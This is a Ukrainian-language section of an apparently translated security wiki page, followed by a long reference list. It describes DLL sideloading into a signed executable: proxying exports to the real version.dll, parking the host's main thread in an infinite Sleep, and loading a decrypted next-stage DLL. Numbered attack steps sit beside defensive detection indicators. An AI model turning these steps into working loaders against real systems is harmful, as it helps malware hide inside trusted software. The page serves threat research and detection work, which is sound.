## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Підміна DLL у підписаному хості з проксіюванням експортів і призупиненням потоку хоста

У деяких ланцюжках підміни DLL додаються заходи **для забезпечення стабільності** , щоб легітимний хост залишався активним достатньо довго для коректного завантаження наступних етапів, а не аварійно завершувався після завантаження шкідливої DLL.<sup>[[11]](#references)</sup>

Зафіксована схема
- Розмістіть довірений EXE поруч зі шкідливою DLL, використовуючи очікувану назву залежності, наприклад `version.dll`.
- Шкідлива DLL **проксіює всі очікувані експорти** до справжньої системної DLL (наприклад, `%SystemRoot%\\System32\\version.dll`), щоб розв’язання імпортів проходило успішно й хостовий процес продовжував працювати.
- Після завантаження шкідлива DLL **патчить точку входу хоста** , щоб основний потік потрапляв у нескінченний цикл `Sleep`, а не завершував роботу чи виконував гілки коду, які призвели б до завершення процесу.
- Справжні шкідливі дії виконує новий потік: він розшифровує назву або шлях DLL наступного етапу (часто використовуються RC4/XOR), а потім запускає її за допомогою `LoadLibrary`.

Чому це важливо
- Звичайне проксіювання DLL зберігає сумісність API, але не гарантує, що хост залишатиметься активним достатньо довго для наступних етапів.
- Призупинення основного потоку за допомогою `Sleep(INFINITE)` — простий спосіб не завершувати підписаний процес, поки завантажувач виконує дешифрування, підготовку або мережеве ініціювання в робочому потоці.
- Пошук лише підозрілого `DllMain` не виявить цей шаблон, якщо підозріла активність починається після того, як точку входу хост-процесу пропатчено й запускається додатковий потік.

Мінімальний порядок дій
1. Скопіюйте підписаний EXE-файл хоста й визначте DLL, яку він завантажує з локального каталогу.
2. Створіть проксі-DLL, яка експортує ті самі функції та переспрямовує виклики до легітимної DLL.
3. У `DllMain(DLL_PROCESS_ATTACH)` створіть робочий потік.
4. У цьому потоці пропатчте точку входу хоста або процедуру запуску основного потоку, щоб вона циклічно викликала `Sleep`.
5. Дешифруйте ім’я/конфігурацію DLL наступного етапу й викличте `LoadLibrary` або завантажте корисне навантаження вручну.

Напрями захисного аналізу
- Підписані процеси завантажують `version.dll` або подібні поширені бібліотеки з власного каталогу програми, а не з `System32`.
- Патчі пам’яті в точці входу процесу невдовзі після завантаження образу, особливо переходи/виклики, переспрямовані до `Sleep`/`SleepEx`.
- Потоки, створені проксі-DLL, які негайно викликають `LoadLibrary` для другої DLL із розшифрованим ім’ям.
- Проксі-DLL із повним набором експортованих функцій, розміщені поруч із виконуваними файлами постачальника у доступних для запису каталогах підготовки, як-от `ProgramData`, `%TEMP%` або шляхах до розпакованих архівів.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Red Canary — аналітичні огляди: січень 2026 року](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 — підвищення привілеїв за допомогою TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store — TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna — TCAPT: перехоплення DLL](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc — перехоплення DLL у Windows. Простий приклад на C.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research — Nimbus Manticore розповсюджує нове шкідливе ПЗ, націлене на Європу](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec — Hack-cessibility: коли перехоплення DLL поєднується з помічниками Windows](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC — api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Монітор процесів Sysinternals](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 — цифрові двійники: анатомія кампаній із розповсюдження Gh0st RAT, що постійно змінюють тактику маскування](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 — спільні інтереси: аналіз кластерів загроз, націлених на уряд країни Південно-Східної Азії](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Усередині Ink Dragon: розкриття мережі ретрансляції та внутрішніх механізмів прихованої наступальної операції](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Бекдор Chrysalis: детальний аналіз інструментарію Lotus Blossom](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno: ланцюжок ZipSlip → перехоплення DLL](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Відстеження шпигунських кампаній угруповання Iranian APT Screening Serpens у 2026 році](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – елемент `<appDomainManagerAssembly>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – елемент `<appDomainManagerType>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – елемент `<probing>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – елемент `<bypassTrustedAppStrongNames>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – елемент `<publisherPolicy>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – елемент `<requiredRuntime>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Швидко й люто: операції Nimbus Manticore під час іранського конфлікту](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – дії завдань](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 націлюється на уряди та критичну інфраструктуру Південно-Східної Азії](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Відтворення та виявлення перехоплення порядку пошуку DLL у Windows за допомогою Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – створення нативних бібліотек за допомогою Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – нативні експорти з Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – порядок пошуку динамічно компонованих бібліотек](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – формат PE](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Виявлення варіанта SectopRAT, вбудованого в легітимне програмне забезпечення](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – Крадіжка LIGHTSHOW (частина перша)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Операція FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – Фреймворк завантаження .NET на основі XAML NetamLoader](https://securelist.com/netamloader/121676)
- [36] [Дослідження ESET — SlippyNunchucks викрадає механізм просування бренду методу введення Sogou](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
- [37] [Розділ 42 – QUIC і Covert: нові RAT на базі HTTP/3 націлені на уряди Південно-Східної Азії](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
